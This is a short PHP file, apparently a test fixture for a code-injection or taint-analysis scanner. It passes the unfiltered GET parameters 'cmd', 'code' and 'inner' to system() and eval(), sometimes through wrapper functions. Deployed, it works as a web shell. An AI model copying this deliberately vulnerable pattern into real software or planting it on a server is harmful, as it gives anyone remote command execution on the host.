<?php
function run($p, $q) {
    system($p);
    return $q;
}
function pass($p) {
    return $p;
}
$cmd = $_GET['cmd'];
run($cmd, 'safe');
$code = pass($_GET['code']);
eval($code);
if (true) {
    $inner = $_GET['inner'];
    eval($inner);
}
